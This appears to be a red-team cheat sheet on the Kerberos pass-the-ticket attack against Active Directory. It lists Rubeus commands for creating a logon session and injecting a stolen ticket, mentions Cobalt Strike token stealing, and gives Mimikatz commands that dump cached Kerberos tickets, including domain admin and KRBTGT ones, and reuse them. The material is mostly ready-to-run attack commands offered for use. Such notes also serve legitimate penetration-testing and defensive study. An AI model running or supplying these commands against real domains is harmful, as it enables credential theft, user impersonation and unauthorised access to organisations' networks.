- Pass the ticket attack. 
- Impersonating users on an AD domain
- Adds kerebros tickets to a logon session
- A logon session can only hold 1 ticket at a time, so it's best to create a logon session to use for this. 
- Creating a new logon session requires you have obtained elevated privileges 

## Rubeus

- Create a new process 

`Rubeus.exe createnetonly /programC:\Windows\System32\cmd.exe` 

- Pass a TGT into the new LUID

`Rubeus.exe ptt /luid:<luid> /ticket:<ticket>`

- If using CS can use the steal_token to impersonate the process created in the first step. 

## Mimikatz

- Use mimikatz to get all the kerberos tickets
  - Check to see if there are any kerberos tickets for the DA
  - Want KRBTGT tickets which might be cached. 


```
privilege::debug
sekurlsa::tickets /export

```

Have a look through the tickets 



To reuse a ticket:

```
privilege::debug
kerberos::ptt ticket.kirbi
```

